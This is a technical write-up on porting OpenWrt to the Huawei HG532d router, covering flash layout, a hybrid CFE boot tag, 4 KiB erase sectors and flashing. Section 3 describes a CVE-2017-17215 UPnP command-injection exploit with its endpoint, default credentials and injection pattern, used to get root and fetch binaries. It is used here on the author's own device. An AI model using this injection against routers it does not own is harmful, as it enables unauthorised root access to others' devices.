# OpenWrt on the Huawei HG532d — technical write-up

## 1. Summary

The Huawei HG532d is a small DSL router based on a Broadcom **BCM6318**
(BMIPS3300, MIPS32 big-endian) with **32 MB RAM**, a **4 MB SPI NOR flash**
(Winbond W25Q32BVSIG, JEDEC `ef 40 16`) and a **BCM43217** 2.4 GHz Wi-Fi chip
on PCIe.

The goal was to run mainline OpenWrt on it without a USB-TTL serial adapter.
A CH341A/SOP8 clip was available only for reading the stock flash, and the
router runs the vulnerable Huawei UPnP daemon (CVE-2017-17215), so flashing
was done over the network from the stock firmware.

Two non-obvious problems had to be solved:

1. **The stock CFE boot loader does not accept the normal OpenWrt/Broadcom
   v6 image tag at boot.** It expects a legacy 0x200-byte tag with a CRC32 at
   offset `0x1fc`. The CFE web recovery uploader, on the other hand, only
   accepts the v6 tag. A hybrid tag satisfying both was constructed.
2. **The stock CFE reports 64 KiB erase blocks**, leaving only one erase
   block for `rootfs_data`, which is too small for JFFS2 (it needs at least
   five). Enabling 4 KiB SPI NOR sectors and adjusting the partition layout
   produced a working, persistent overlay.

The result is a booting OpenWrt 6.18.68 system with SSH, Ethernet, LEDs,
persistent JFFS2 overlay and a detected BCM43217 radio.

---

## 2. Target hardware and stock flash

### Hardware

| Component | Detail |
|---|---|
| SoC | Broadcom BCM6318B0, BMIPS3300, 333 MHz |
| RAM | 32 MB |
| Flash | Winbond W25Q32BVSIG, 4 MiB SPI NOR (`ef 40 16`) |
| Wi-Fi | BCM43217 802.11n 2.4 GHz on PCIe |
| Ethernet | 4-port Broadcom switch (b53-compatible) |
| Console | ttyS0 115200 8N1 (not used) |

### Stock flash layout

The stock flash was read twice with a CH341A + SOP8 clip and verified
identical (SHA-256
`5a052dd3c92ad64c514664fadfc059b48a0bb5a561fcad1ef7b9a2705734475c`):

| Flash offset | Contents |
|---|---|
| `0x000000`–`0x010000` | CFE boot loader (LZMA-compressed) |
| `0x010000`–`0x011000` | Legacy boot tag sector |
| `0x011000`–`0x101000` | Stock kernel (12-byte CFE wrapper + LZMA_Alone) |
| `0x101000`–`0x3f4000` | Stock SquashFS rootfs |
| `0x3f4000`–`0x3f5000` | Erased padding |
| `0x3f5000`–`0x3fe000` | Huawei config blob (encrypted/opaque, read-only) |
| `0x3fe000`–`0x3ff000` | Factory equipment data; LAN MAC at `+0x68` |
| `0x3ff000`–`0x400000` | Upgrade/boot flag sector (`MAINSS`) |

The factory LAN MAC is at flash `0x3fe068` (`88:ce:fa:75:dd:3e`); the Wi-Fi
MAC is `+6` (`88:ce:fa:75:dd:44`).

The stock firmware is Linux 2.6.30 with a Huawei/Broadcom MTD driver. Its MTD
layout is unusual (multiple overlapping views of flash); notably `/dev/mtd1`
is the whole 4 MB flash (`all`), which is what `mtdflash` writes to.

---

## 3. Access without UART: CVE-2017-17215 + mtdflash

### 3.1 UPnP command injection

The stock firmware exposes a WANPPPConnection UPnP endpoint on TCP **37215**:

```
POST /ctrlt/DeviceUpgrade_1
Authorization: Digest username="dslf-config", password="admin"
```

The `NewDownloadURL` field is passed to a shell command without sanitisation,
allowing command substitution with `$(...)`. The shell command runs as root.

The tool creates a local HTTP server, sends a SOAP request whose
`NewDownloadURL` contains `http://<pc>:<port>/$({ command ; })`, and waits for
the router's `upg` process to call back to the HTTP server. Redirecting the
command's stdout/stderr to `/dev/null` makes the substitution expand to an
empty string, producing a deterministic callback to `/` that confirms
completion.

### 3.2 File transfer with Huawei's wget

The stock firmware has a customised `/usr/bin/wget`. It supports:

- `-g -P <port> -l <local> -r <remote-path> <host>` to download a file from an
  HTTP server on the PC to `/tmp` on the router.

`flash_hg532d.py` uploads two files this way from one local HTTP server:

- `/mtdflash` → `/tmp/mtdflash`
- `/openwrt.bin` → `/tmp/openwrt.bin`

The Huawei wget is used instead of `nc`/`tftp` because it is present in the
stock firmware and reliably transfers large binaries over HTTP.

### 3.3 Static MIPS `mtdflash`

`tools/mtdflash` is a small statically linked MIPS big-endian binary. It:

1. Opens an MTD character device (`/dev/mtd1`, the whole flash on stock).
2. Erases the target range with `MEMERASE` in 4 KiB sectors.
3. Writes the supplied image from the requested flash offset.
4. Optionally reads it back and compares it byte-for-byte.
5. Reports `FLASH_OK` or `FLASH_FAIL` over HTTP to the PC's callback server.
6. Optionally calls `reboot(RB_AUTOBOOT)`.

The one-command flashing script pads the hybrid image with `0xff` up to flash
offset `0x3f5000` (the start of the config partition). This makes `mtdflash`
erase and write through the future `rootfs_data` area, leaving it clean so the
new kernel can create the JFFS2 filesystem on first boot. The config,
equipment and upgrade-flag partitions at `0x3f5000` and above are never
touched.

---

## 4. CFE reverse engineering and the hybrid tag

### 4.1 Legacy boot tag

The stock CFE loads firmware at flash `0x10000`. On boot it computes a raw
CRC32 (init `0xffffffff`, no final complement) over the first `0x1fc` bytes
of a 0x200-byte tag block and compares it with the 32-bit word at offset
`0x1fc`, stored **little-endian**.

Legacy tag fields relevant to boot (all big-endian unless noted):

| Offset | Size | Meaning / stock value |
|---|---|---|
| `0x004` | 8 | Signature `bcm9631\0` |
| `0x00c` | 16 | Board ID `96318_hg532d` |
| `0x02c` | 4 | `1` |
| `0x038` | 4 | System type `2` |
| `0x03c` | 4 | Rootfs length (`0x2f3000` stock) |
| `0x040` | 4 | Kernel length (`0xef881` stock) |
| `0x0f8` | 4 | `0x40` |
| `0x0fc` | 4 | `0x40` |
| `0x100`–`0x1fb` | 252 | Huawei layout / feature table |
| `0x10c` | 4 | Kernel offset in KiB (`0x44` → flash `0x11000`) |
| `0x114` | 4 | Rootfs offset in KiB (stock `0x404` → `0x101000`) |
| `0x11c` | 4 | Secondary/slave offset in KiB (stock `0xfd4`) |
| `0x1fc` | 4 | Raw CRC32 over `0x000..0x1fb`, stored LE |

The boot-flag sector at `0x3ff000` starts with `MAINSS` (main system). The
CFE boot path for main system reads `tag[0x38] == 2`, uses `tag[0x10c]` to
compute the kernel flash address:

```
(B8000000 + (tag[0x10c] << 10))   # B8011000 = flash offset 0x11000
```

and reads `tag[0x40]` bytes. The kernel is wrapped in a 12-byte header:

```
struct kernelhdr { u32 loadaddr; u32 entry; u32 lzmalen; };   // big-endian
```

followed by an LZMA_Alone stream. For OpenWrt, `loadaddr = entry = 0x81000000`;
CFE decompresses the LZMA stream there and jumps to `0x81000000`, where the
OpenWrt relocation loader runs.

### 4.2 CFE web recovery uploader

When CFE cannot boot, it starts a tiny `micro_httpd` web recovery server at
`192.168.1.1`. Its `POST /upload.cgi` handler accepts a Broadcom **v6** image
tag (the standard OpenWrt `imagetag` format, 0x100 bytes):

- `tagVersion` at `0x00` must be a one-character string (`"6"`).
- `chipid` at `0x26` is a hex string and must match the hardware (`"6318"`).
- `headerCRC` at `0xec` is a big-endian raw CRC32 over tag bytes `0x00..0xeb`.
- `imageCRC` at `0xd8` is a raw CRC32 over `totalLength` bytes of payload,
  where `totalLength` is the decimal ASCII string at `0x3e`.
- `cfeAddress` at `0x48` = `"0"` skips flashing CFE.
- `flashImageStart` at `0x5e` (`"3217096960"` → `0xBFC10100`) tells the flasher
  to write at flash offset `0x10000`.

Before writing, the flasher **modifies the tag**:

- `dualImage` at `0x8a` is set to `sprintf("%d", previous + 1)`.
- `headerCRC` at `0xec` is recomputed over the modified `0x00..0xeb`.

It then writes the tag plus payload starting at `0x10000`. Each web upload
therefore changes bytes `0x8a` and `0xec` in the image.

### 4.3 The hybrid tag

The OpenWrt v6 tag and the legacy CFE boot tag both start at `0x10000`. The
following overlay makes one image satisfy both:

- `0x000..0x003`: `"6\0\0\0"` (v6 tagVersion; legacy boot ignores it)
- `0x004..0x00b`: `"bcm9631\0"` (legacy magic)
- `0x00c..0x01b`: `"96318_hg532d\0\0\0\0"` (legacy board ID)
- `0x026..0x02b`: `"6318\0\0"` (v6 chip id)
- `0x02c..0x03b`: legacy fields `1`, zeros, system type `2`
- `0x03c..0x03f`: legacy rootfs length
- `0x040..0x043`: legacy kernel length
- `0x048`: `"0"` (v6 cfeAddress), `0x054`: `"0"` (v6 cfeLength)
- `0x05e..0x069`: `"3217096960\0\0"` (v6 flashImageStart)
- `0x06a..0x073`: decimal rootfs length (v6 flashRootLength)
- `0x074..0x07f`: `"3217096960\0\0"` (v6 kernelAddress)
- `0x080..0x089`: decimal kernel/padding length (v6 kernelLength)
- `0x08a`: dualImage (written by CFE flasher in web mode, or pre-set for
  direct flashing)
- `0x0d8..0x0db`: `0xffffffff` (v6 imageCRC for 0 payload bytes)
- `0x0ec..0x0ef`: v6 headerCRC
- `0x0f0..0x0ff`: legacy tail (`0x40` at `0xf8` and `0xfc`)
- `0x100..0x1fb`: legacy table, with `0x110`/`0x114` updated to our
  kernel/rootfs offsets
- `0x1fc..0x1ff`: legacy raw CRC32 over `0x000..0x1fb`, little-endian

Two field collisions required deliberate handling:

1. The v6 `totalLength` string at `0x3e..0x47` overlaps the legacy rootfs and
   kernel length fields at `0x3c/0x40`. The rootfs padded length is chosen so
   `tag[0x3e]` is the non-digit byte `0x70` (`p` from rootfs length
   `0x1b7000`). `strtoul()` therefore returns 0, and the v6 `imageCRC` is set
   to the raw CRC32 of an empty buffer (`0xffffffff`).
2. The legacy CRC at `0x1fc` covers the v6 headerCRC and dualImage bytes.
   - In **direct** mode (used by `flash_hg532d.py`), the tag already contains
     the final dualImage value and recomputed headerCRC; the legacy CRC is
     computed over those exact final bytes.
   - In **CFE web recovery** mode, the flasher rewrites `0x8a` and `0xec`
     after upload. The legacy CRC must be computed over the tag *after* those
     modifications. `make_hg532d_hybrid.py --mode cfe --dual-image <N>`
     supports this, but `<N>` must equal the next counter value in flash. In
     testing, the counter incremented with each upload (`0,1,2,3,4...`) until
     a matching upload at value 5 booted successfully. Direct flashing avoids
     this dependency entirely.

### 4.4 Final flash layout used by the port

| Flash offset | Size | Label / purpose |
|---|---|---|
| `0x000000`–`0x010000` | 64 KiB | `cfe` (stock CFE, untouched) |
| `0x010000`–`0x011000` | 4 KiB | `tag` (hybrid legacy/v6 tag) |
| `0x011000`–`0x228000` | `0x217000` | `kernel` (OpenWrt kernel + DTB) |
| `0x228000`–`0x3f5000` | `0x1cd000` | `rootfs` (SquashFS) |
| `0x3df000`–`0x3f5000` | `0x16000` | `rootfs_data` (JFFS2, 22 × 4 KiB blocks) |
| `0x3f5000`–`0x3fe000` | `0x9000` | `config` (stock Huawei config, read-only) |
| `0x3fe000`–`0x3ff000` | 4 KiB | `equip` (MAC/factory data, read-only) |
| `0x3ff000`–`0x400000` | 4 KiB | `upgflag` (`MAINSS`, read-only) |

`rootfs_data` is created at runtime by the OpenWrt `mtdsplit` squashfs parser
inside the `rootfs` partition; it is not a separate DTS partition.

---

## 5. OpenWrt port details

### 5.1 Device recipe and DTS

`patches/0001-bmips-add-huawei-hg532d-support.patch` adds:

- `target/linux/bmips/image/bcm6318.mk`: `Device/huawei_hg532d` using
  `Device/bcm63xx-cfe`, `CHIP_ID=6318`, `CFE_BOARD_ID=96318_hg532d`,
  `FLASH_MB=4`, and packages `kmod-b43`, `broadcom-43217-sprom`,
  `kmod-leds-bcm6328`.
- `target/linux/bmips/dts/bcm6318-huawei-hg532d.dts`:
  - fixed flash partitions matching the table above; the `equip` partition
    exposes an NVMEM cell `macaddr@68` (base MAC), and `bcm43217-sprom`
    requests slot `+6` for Wi-Fi;
  - Ethernet MAC taken from `macaddr_equip`;
  - 4-port b53 switch port mapping to PHY 1–4 (`lan4`..`lan1`);
  - six active-low LEDs on GPIO 0,1,2,8,9,10;
  - three keys (WLAN GPIO21, WPS GPIO33, reset GPIO34) using
    `gpio-keys-polled`;
  - PCIe, UART and HSSPI enabled.
- `bcm6318/base-files/etc/board.d/02_network`: assigns `lan1..lan4` to LAN.
- `bcm6318/base-files/etc/uci-defaults/20_hg532d_lan`: sets static LAN IP
  `192.168.1.254/24` on first boot, avoiding a conflict with the common
  upstream `192.168.1.1`.
- `bcm6318/config-6.18`: disables SMP (the single-core BMIPS3300 is more
  stable without SMP) and enables
  `CONFIG_MTD_SPI_NOR_USE_4K_SECTORS=y`.

### 5.2 Image size trimming

`patches/0002-bmips-trim-default-packages-for-small-flash.patch` makes a build
fit into 4 MB:

- Marks `small_flash` in `target/linux/bmips/Makefile`, sets
  `DEVICE_TYPE:=basic`, and filters `ca-bundle libustream-mbedtls
  uclient-fetch ethtool kmod-gpio-button-hotplug` out of default packages.
- Omits `apk-mbedtls`/`opkg` from `DEFAULT_PACKAGES` when `small_flash` is
  enabled, and removes `/lib/apk` from the rootfs if no package manager is
  installed.

The resulting image has no package manager and no LuCI/uhttpd, leaving a small
persistent JFFS2 overlay (~60 KiB free after first boot).

### 5.3 4 KiB erase sectors and JFFS2

The initial port booted but mounted a temporary tmpfs overlay:

```
mtd: partition "rootfs" doesn't start on an erase/write block boundary -- force read-only
# later:
jffs2: Too few erase blocks (1)
```

Without `CONFIG_MTD_SPI_NOR_USE_4K_SECTORS`, the SPI NOR driver advertised
64 KiB erase blocks. The rootfs started at `0x224000` (not 64 KiB aligned), and
the only remaining block for `rootfs_data` was one 64 KiB block. JFFS2
requires at least five erase blocks, so formatting/mounting failed.

Fixes:

- Enable `CONFIG_MTD_SPI_NOR_USE_4K_SECTORS=y` in the target kernel config.
- Move the rootfs to a 4 KiB-aligned `0x228000` and give it `0x1cd000` bytes.
- Leave the region `0x3df000..0x3f5000` clean (`0xff`) when flashing. With
  4 KiB sectors this yields 22 erase blocks for `rootfs_data`, and JFFS2
  formats and mounts at `/overlay`.

After a clean first boot, `/dev/mtdblock4` is mounted on `/overlay` as JFFS2
and overlayfs uses `upperdir=/overlay/upper`. A generated SSH host key and
other `/etc` changes persist across reboots.

---

## 6. Flashing workflow and first boot

From a stock HG532d:

1. Build OpenWrt with the two patches (target profile `huawei_hg532d`).
2. Run `tools/make_hg532d_hybrid.py --mode direct` on the built `cfe.bin` and
   `root.squashfs` to produce `hg532d-openwrt.bin` (3,993,600 bytes).
3. Run `tools/flash_hg532d.py --image hg532d-openwrt.bin --listen-ip <pc-ip>`.

The flash script serves `mtdflash` and the padded image (4,079,616 bytes; padded
with `0xff` to flash `0x3f5000`), uses CVE-2017-17215 to run Huawei wget on the
router, then executes:

```
/tmp/mtdflash /dev/mtd1 0x10000 /tmp/openwrt.bin 0x1000 verify <pc-ip> <port> reboot
```

`/dev/mtd1` is the whole 4 MB flash on stock. The erasure/write covers
`0x10000..0x3f4fff`, preserving CFE and the config/equip/upgflag partitions.
`mtdflash` verifies the readback and sends `/FLASH_OK` before rebooting.

On first boot:

- CFE validates the legacy tag CRC, finds `MAINSS`, loads the kernel from
  `0x11000` via `tag[0x40]` length and the 12-byte wrapper + LZMA flow.
- The OpenWrt kernel decompresses, starts the relocation loader, mounts the
  rootfs at `0x228000`, and creates `rootfs_data` at `0x3df000`.
- First boot formats JFFS2 and can take **several minutes** on the 333 MHz
  CPU. Subsequent boots take around 1–1.5 minutes; wait for ping/SSH before
  assuming failure.
- OpenWrt comes up at `192.168.1.254`; `ssh root@192.168.1.254` with an empty
  password.

---

## 7. Verification results

- Kernel: Linux 6.18.68, machine `Huawei HG532d`, 32 MB RAM detected.
- MTD: 8 partitions as in the layout table; all report `erasesize 0x1000`.
- Rootfs: SquashFS from `0x228000`; JFFS2 `/dev/mtdblock4` mounted on
  `/overlay`; overlayfs on `/` persistent; ~60 KiB free.
- Ethernet: `bcm6368-enetsw` + `b53-switch` found all four PHYs, `lan1` link
  up; MAC `88:ce:fa:75:dd:3e` from equipment data.
- Wi-Fi: BCM43217 found via `bcma`/`b43`, SPROM loaded from `broadcom-43217-sprom`
  with MAC `88:ce:fa:75:dd:44`; firmware files in `/lib/firmware/b43`; 2.4 GHz
  channels available. Default wireless config is disabled.
- LEDs: all six GPIO LEDs registered plus `b43-phy0::rx/tx`; `green:power` on.
- Buttons: `/proc/bus/input/devices` is empty; `gpio-keys-polled` support is
  not included in the image yet.

### Known limitations / future work

- Add `kmod-input-gpio-keys-polled` (and enable it) to make WLAN/WPS/reset
  buttons work.
- Configure Wi-Fi SSID/encryption and enable `radio0`.
- No LuCI/uhttpd due to space; LuCI needs several MB and cannot fit with the
  current package set. A minimal static HTTP server might fit in `/tmp` but
  not persistently with only ~60 KiB overlay.
- Implement a custom sysupgrade path for the legacy CFE layout (or keep
  reflashing over raw MTD/CH341A).
- Boot time is slow due to the 333 MHz CPU and dropbear host-key work on first
  boot.

---

## 8. Recovery

- The stock CFE (`0x000000..0x00ffff`), config blob (`0x3f5000..0x3fe000`),
  equip data (`0x3fe000..0x3ff000`) and upgflag (`0x3ff000..0x400000`) are left
  intact by this port.
- Keep the full 4 MB CH341A backup and verify it before/after flashing. Restore
  with `flashrom -p ch341a_spi -c W25Q32BV/W25Q32CV/W25Q32DV -w backup.bin` if
  needed.
- If an uploaded image tag is invalid, stock CFE enters its web recovery page
  at `http://192.168.1.1/` (server header `micro_httpd`), not OpenWrt.
- When using the CFE recovery uploader, remember that the Broadcom v6 tag
  validation and the legacy boot-tag CRC are different formats; use the hybrid
  image builder and account for the `dualImage` counter if uploading through
  the web page.

---

## 9. Repository files

- `patches/0001-bmips-add-huawei-hg532d-support.patch` — device support, DTS,
  network defaults, 4 KiB erase sectors, SMP off.
- `patches/0002-bmips-trim-default-packages-for-small-flash.patch` — size
  trimming for 4 MB flash.
- `configs/hg532d.config` — minimal target/package config fragment.
- `tools/mtdflash.c` / `tools/mtdflash` — static MIPS raw flash utility.
- `tools/make_hg532d_hybrid.py` — constructs the hybrid legacy/v6 CFE image.
- `tools/flash_hg532d.py` — one-command UPnP RCE + flash + reboot tool.

Base OpenWrt revision used for verification:
`113edb8ac59ca19181894dcf1717fa5e76f7414e`.
